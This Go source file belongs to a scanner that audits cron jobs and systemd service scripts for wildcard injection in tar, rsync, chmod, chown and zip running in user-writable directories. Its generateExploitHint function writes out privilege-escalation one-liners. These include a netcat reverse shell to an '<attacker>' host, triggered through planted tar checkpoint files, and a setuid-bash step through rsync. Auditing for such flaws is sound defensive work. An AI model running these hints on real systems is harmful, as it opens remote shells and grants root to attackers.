package scanners

import (
	"fmt"
	"io"
	"os"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"syscall"
	"talaria/models"
)

// WildcardResult represents a detected wildcard injection vulnerability.
type WildcardResult = models.WildcardResult

var vulnerableWildcardCmds = []string{"tar", "rsync", "chmod", "chown", "7z", "zip"}

var reCdDir = regexp.MustCompile(`(?:^|[;&|]\s*)cd\s+([^\s;&|]+)`)

var cronWildcardSpecialSchedules = map[string]bool{
	"@reboot":   true,
	"@yearly":   true,
	"@annually": true,
	"@monthly":  true,
	"@weekly":   true,
	"@daily":    true,
	"@midnight": true,
	"@hourly":   true,
}

// ScanWildcardInjections audits cron files and systemd service scripts for wildcard injection vulnerabilities.
func ScanWildcardInjections() ([]WildcardResult, error) {
	var results []WildcardResult
	userCtx := GetUserContext()
	seen := make(map[string]bool)

	// 1. Audit Crontabs and Cron drop-in directories
	cronDirs := []string{
		"/etc/crontab",
		"/etc/cron.d",
		"/etc/cron.daily",
		"/etc/cron.hourly",
		"/etc/cron.weekly",
		"/etc/cron.monthly",
		"/var/spool/cron",
		"/var/spool/cron/crontabs",
	}

	for _, target := range cronDirs {
		info, err := os.Stat(target)
		if err != nil {
			continue
		}

		if info.IsDir() {
			entries, err := os.ReadDir(target)
			if err != nil {
				continue
			}
			for _, entry := range entries {
				if entry.IsDir() || strings.HasPrefix(entry.Name(), ".") {
					continue
				}
				filePath := filepath.Join(target, entry.Name())
				inspectCronOrScriptFile(filePath, userCtx, &results, seen)
			}
		} else {
			inspectCronOrScriptFile(target, userCtx, &results, seen)
		}
	}

	// 2. Audit Systemd Service unit ExecStart scripts
	serviceDirs := []string{
		"/etc/systemd/system",
		"/lib/systemd/system",
		"/usr/lib/systemd/system",
	}

	for _, sDir := range serviceDirs {
		entries, err := os.ReadDir(sDir)
		if err != nil {
			continue
		}
		for _, entry := range entries {
			if entry.IsDir() || !strings.HasSuffix(entry.Name(), ".service") {
				continue
			}
			sFile := filepath.Join(sDir, entry.Name())
			inspectServiceFile(sFile, userCtx, &results, seen)
		}
	}

	return results, nil
}

func inspectCronOrScriptFile(filePath string, userCtx *UserContext, results *[]WildcardResult, seen map[string]bool) {
	file, err := os.Open(filePath)
	if err != nil {
		return
	}
	defer file.Close()

	scanner := newLineScanner(file)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if strings.HasPrefix(line, "#") || line == "" {
			continue
		}

		cronUser, cmd, ok := parseCronWildcardEntry(filePath, line)
		if !ok {
			continue
		}
		if isSameNonRootUser(userCtx, cronUser) {
			continue
		}

		checkCommandForWildcard(filePath, cmd, "", userCtx, results, seen)
	}
}

func parseCronWildcardEntry(filePath, line string) (cronUser, cmd string, ok bool) {
	fields := strings.Fields(line)
	if len(fields) == 0 {
		return "", "", false
	}

	if cronWildcardSpecialSchedules[strings.ToLower(fields[0])] {
		if isSystemCron(filePath) && len(fields) >= 3 {
			return fields[1], strings.Join(fields[2:], " "), true
		}
		if isUserSpoolCron(filePath) && len(fields) >= 2 {
			return filepath.Base(filePath), strings.Join(fields[1:], " "), true
		}
		return "", "", false
	}

	if len(fields) < 6 {
		return "", "", false
	}
	if len(fields) >= 7 && isSystemCron(filePath) {
		return fields[5], strings.Join(fields[6:], " "), true
	}
	if isUserSpoolCron(filePath) {
		return filepath.Base(filePath), strings.Join(fields[5:], " "), true
	}
	return "", strings.Join(fields[5:], " "), true
}

func inspectServiceFile(serviceFile string, userCtx *UserContext, results *[]WildcardResult, seen map[string]bool) {
	file, err := os.Open(serviceFile)
	if err != nil {
		return
	}
	defer file.Close()

	var workingDir, serviceUser string
	var execCommands []string
	section := ""

	scanner := newLineScanner(file)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" || strings.HasPrefix(line, "#") || strings.HasPrefix(line, ";") {
			continue
		}
		if strings.HasPrefix(line, "[") && strings.HasSuffix(line, "]") {
			section = strings.TrimSpace(line[1 : len(line)-1])
			continue
		}
		if section != "" && section != "Service" {
			continue
		}
		key, val, hasEq := strings.Cut(line, "=")
		if !hasEq {
			continue
		}
		key = strings.TrimSpace(key)
		val = strings.Trim(strings.TrimSpace(val), `"'`)
		switch key {
		case "User":
			serviceUser = val
		case "WorkingDirectory":
			if strings.HasPrefix(val, "-/") {
				val = val[1:]
			}
			workingDir = val
		case "ExecStart":
			cmd := strings.TrimLeft(val, "-+@!")
			if cmd != "" {
				execCommands = append(execCommands, cmd)
			}
		}
	}

	if isSameNonRootUser(userCtx, serviceUser) {
		return
	}

	for _, cmd := range execCommands {
		checkCommandForWildcard(serviceFile, cmd, workingDir, userCtx, results, seen)
	}
}

func isSameNonRootUser(userCtx *UserContext, targetUser string) bool {
	if userCtx == nil || userCtx.UID == 0 || targetUser == "" {
		return false
	}
	return targetUser == userCtx.Username || targetUser == strconv.Itoa(userCtx.UID)
}

func isSystemCron(path string) bool {
	slashed := filepath.ToSlash(path)
	return slashed == "/etc/crontab" ||
		strings.HasPrefix(slashed, "/etc/cron.d/") ||
		filepath.Base(slashed) == "crontab" ||
		filepath.Base(filepath.Dir(slashed)) == "cron.d"
}

func isUserSpoolCron(path string) bool {
	slashed := filepath.ToSlash(path)
	return strings.HasPrefix(slashed, "/var/spool/cron/") || strings.Contains(slashed, "/var/spool/cron/")
}

// checkCommandForWildcard analyzes a command line or references to shell scripts.
func checkCommandForWildcard(sourceFile, cmd, specifiedWorkingDir string, userCtx *UserContext, results *[]WildcardResult, seen map[string]bool) {
	// First check: does the command itself have a vulnerable wildcard call?
	for _, vCmd := range vulnerableWildcardCmds {
		if hasWildcardCall(cmd, vCmd) {
			evalDir := determineWorkingDir(cmd, vCmd, specifiedWorkingDir, sourceFile, userCtx)
			reportWildcard(sourceFile, "", cmd, vCmd, evalDir, userCtx, results, seen)
			return
		}
	}

	// Second check: does the command execute a shell script that contains wildcards?
	scriptPath := extractScriptPath(cmd)
	if scriptPath != "" {
		inspectScriptContent(sourceFile, scriptPath, specifiedWorkingDir, userCtx, results, seen)
	}
}

// extractScriptPath extracts the path of a script from an invocation like `bash /path/to/script.sh` or `/opt/backup.sh`.
func extractScriptPath(cmd string) string {
	parts := strings.Fields(cmd)
	if len(parts) == 0 {
		return ""
	}

	first := parts[0]
	// Handle leading modifiers like '-' or '+'
	first = strings.TrimPrefix(first, "-")
	first = strings.TrimPrefix(first, "+")

	interpreters := map[string]bool{
		"bash": true, "sh": true, "dash": true, "zsh": true,
	}

	base := filepath.Base(first)
	if interpreters[base] && len(parts) > 1 {
		for _, arg := range parts[1:] {
			if !strings.HasPrefix(arg, "-") && (strings.HasSuffix(arg, ".sh") || strings.HasPrefix(arg, "/")) {
				return arg
			}
		}
	} else if strings.HasPrefix(first, "/") && (strings.HasSuffix(first, ".sh") || isExecutableScript(first)) {
		return first
	}

	return ""
}

func isExecutableScript(path string) bool {
	info, err := os.Stat(path)
	if err != nil || info.IsDir() {
		return false
	}
	return info.Mode().Perm()&0111 != 0
}

func inspectScriptContent(sourceFile, scriptPath, specifiedWorkingDir string, userCtx *UserContext, results *[]WildcardResult, seen map[string]bool) {
	file, err := os.Open(scriptPath)
	if err != nil {
		return
	}
	defer file.Close()

	// Limit script inspection to 64KB to avoid memory bloat
	reader := io.LimitReader(file, 64*1024)
	scanner := newLineScanner(reader)

	currentWorkingDir := specifiedWorkingDir
	if currentWorkingDir == "" {
		currentWorkingDir = filepath.Dir(scriptPath)
	}

	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if strings.HasPrefix(line, "#") || line == "" {
			continue
		}

		// Track cd directory changes within the script
		if cdMatch := reCdDir.FindStringSubmatch(line); len(cdMatch) > 1 {
			targetDir := strings.Trim(cdMatch[1], `"'`)
			if filepath.IsAbs(targetDir) {
				currentWorkingDir = targetDir
			} else {
				currentWorkingDir = filepath.Clean(filepath.Join(currentWorkingDir, targetDir))
			}
		}

		for _, vCmd := range vulnerableWildcardCmds {
			if hasWildcardCall(line, vCmd) {
				evalDir := selectWritableWildcardDir(line, vCmd, currentWorkingDir, userCtx)
				reportWildcard(sourceFile, scriptPath, line, vCmd, evalDir, userCtx, results, seen)
			}
		}
	}
}

type wildcardShellToken struct {
	text            string
	hasUnquotedStar bool
	isFlag          bool
}

func tokenizeWildcardShellSegments(line string) [][]wildcardShellToken {
	var segments [][]wildcardShellToken
	var curSeg []wildcardShellToken
	var buf strings.Builder
	var inToken, hasStar, startsWithDash, inSingle, inDouble, escaped bool

	flushToken := func() {
		if inToken {
			curSeg = append(curSeg, wildcardShellToken{text: buf.String(), hasUnquotedStar: hasStar, isFlag: startsWithDash})
			buf.Reset()
			inToken, hasStar, startsWithDash = false, false, false
		}
	}
	flushSeg := func() {
		flushToken()
		if len(curSeg) > 0 {
			segments = append(segments, curSeg)
			curSeg = nil
		}
	}

	for i := 0; i < len(line); i++ {
		ch := line[i]
		if escaped {
			buf.WriteByte(ch)
			escaped = false
			continue
		}
		if inSingle {
			if ch == '\'' {
				inSingle = false
			} else {
				buf.WriteByte(ch)
			}
			continue
		}
		if inDouble {
			if ch == '\\' && i+1 < len(line) {
				escaped = true
			} else if ch == '"' {
				inDouble = false
			} else {
				buf.WriteByte(ch)
			}
			continue
		}
		if ch == '#' && !inToken {
			break
		}
		switch ch {
		case ' ', '\t', '\r', '\n':
			flushToken()
		case ';', '&', '|':
			flushSeg()
		case '\\', '\'', '"':
			inToken = true
			escaped = ch == '\\'
			inSingle = ch == '\''
			inDouble = ch == '"'
		default:
			if !inToken {
				inToken = true
				startsWithDash = ch == '-'
			}
			hasStar = hasStar || ch == '*'
			buf.WriteByte(ch)
		}
	}
	flushSeg()
	return segments
}

func findWildcardArgs(seg []wildcardShellToken, vCmd string) []string {
	idx := 0
	for idx < len(seg) && !seg[idx].isFlag && strings.Contains(seg[idx].text, "=") {
		idx++
	}
	if idx >= len(seg) || filepath.Base(seg[idx].text) != vCmd {
		return nil
	}

	var args []string
	pastDoubleDash := false
	for _, tok := range seg[idx+1:] {
		if !pastDoubleDash && tok.text == "--" {
			pastDoubleDash = true
			continue
		}
		if !pastDoubleDash && tok.isFlag {
			continue
		}
		if tok.hasUnquotedStar {
			args = append(args, tok.text)
		}
	}
	return args
}

func hasWildcardCall(line, vCmd string) bool {
	for _, seg := range tokenizeWildcardShellSegments(line) {
		if len(findWildcardArgs(seg, vCmd)) > 0 {
			return true
		}
	}
	return false
}

func wildcardArgDir(arg, baseDir string) string {
	idx := strings.IndexAny(arg, "*?[")
	prefix := arg
	if idx >= 0 {
		prefix = arg[:idx]
	}
	if !strings.Contains(prefix, "/") {
		return baseDir
	}
	dir := filepath.Dir(prefix)
	if filepath.IsAbs(dir) {
		return dir
	}
	if baseDir != "" {
		return filepath.Clean(filepath.Join(baseDir, dir))
	}
	return dir
}

func selectWritableWildcardDir(cmd, vCmd, baseDir string, userCtx *UserContext) string {
	var candidates []string
	for _, seg := range tokenizeWildcardShellSegments(cmd) {
		for _, arg := range findWildcardArgs(seg, vCmd) {
			candidates = append(candidates, wildcardArgDir(arg, baseDir))
		}
	}
	if len(candidates) == 0 {
		return baseDir
	}
	for _, dir := range candidates {
		if isDirWritableByUser(dir, userCtx) {
			return dir
		}
	}
	return candidates[0]
}

func isDirWritableByUser(dir string, userCtx *UserContext) bool {
	if userCtx == nil || dir == "" {
		return false
	}
	info, err := os.Stat(dir)
	if err != nil || !info.IsDir() {
		return false
	}
	stat, ok := info.Sys().(*syscall.Stat_t)
	if !ok {
		return false
	}
	return userCtx.CanWrite(int(stat.Uid), int(stat.Gid), stat.Mode)
}

func determineWorkingDir(cmd, vCmd, specifiedWorkingDir, sourceFile string, userCtx *UserContext) string {
	baseDir := specifiedWorkingDir
	if baseDir == "" {
		if cdMatch := reCdDir.FindStringSubmatch(cmd); len(cdMatch) > 1 {
			targetDir := strings.Trim(cdMatch[1], `"'`)
			if filepath.IsAbs(targetDir) {
				baseDir = targetDir
			}
		}
	}
	if baseDir == "" {
		if filepath.IsAbs(sourceFile) {
			baseDir = filepath.Dir(sourceFile)
		} else {
			baseDir = "/tmp"
		}
	}
	return selectWritableWildcardDir(cmd, vCmd, baseDir, userCtx)
}

func reportWildcard(sourceFile, scriptPath, cmd, vCmd, workingDir string, userCtx *UserContext, results *[]WildcardResult, seen map[string]bool) {
	isWritable := isDirWritableByUser(workingDir, userCtx)
	if !isWritable {
		return
	}

	dedup := fmt.Sprintf("%s|%s|%s|%s|%s", sourceFile, scriptPath, vCmd, workingDir, cmd)
	if seen[dedup] {
		return
	}
	seen[dedup] = true

	riskLevel := "CRITICAL"
	exploitHint := generateExploitHint(vCmd, workingDir)
	reason := fmt.Sprintf("Executed '%s' with wildcard (*) inside user-writable directory '%s' (Privilege Escalation via argument injection)", vCmd, workingDir)

	*results = append(*results, WildcardResult{
		SourceFile:    sourceFile,
		ScriptPath:    scriptPath,
		Command:       cmd,
		VulnerableCmd: vCmd,
		WorkingDir:    workingDir,
		RiskLevel:     riskLevel,
		IsWritableDir: isWritable,
		Reason:        reason,
		ExploitHint:   exploitHint,
		Remediation:   fmt.Sprintf("Replace wildcard arguments in %s with explicit file paths or avoid passing '*' directly to %s", sourceFile, vCmd),
		ComplianceTag: "CIS-Linux-5.1.2 / NIST-AC-6",
		IsDangerous:   true,
	})
}

func generateExploitHint(vCmd, workingDir string) string {
	switch vCmd {
	case "tar":
		return fmt.Sprintf("In %s: echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <attacker> <port> >/tmp/f' > shell.sh && chmod +x shell.sh && touch -- '--checkpoint=1' && touch -- '--checkpoint-action=exec=sh shell.sh'", workingDir)
	case "rsync":
		return fmt.Sprintf("In %s: echo 'chmod u+s /bin/bash' > shell.sh && chmod +x shell.sh && touch -- '-e sh shell.sh'", workingDir)
	case "chmod":
		return fmt.Sprintf("In %s: touch -- '--reference=/etc/shadow' (will copy permissions from reference file to all matched files)", workingDir)
	case "chown":
		return fmt.Sprintf("In %s: touch -- '--reference=/tmp/my_file' (will set owner to match reference file across all targets)", workingDir)
	case "7z", "zip":
		return fmt.Sprintf("In %s: Plant malicious symlinks or injection parameter files matching archive flags before root execution", workingDir)
	default:
		return fmt.Sprintf("Create files matching command-line switches in %s to inject arbitrary parameters into %s", workingDir, vCmd)
	}
}
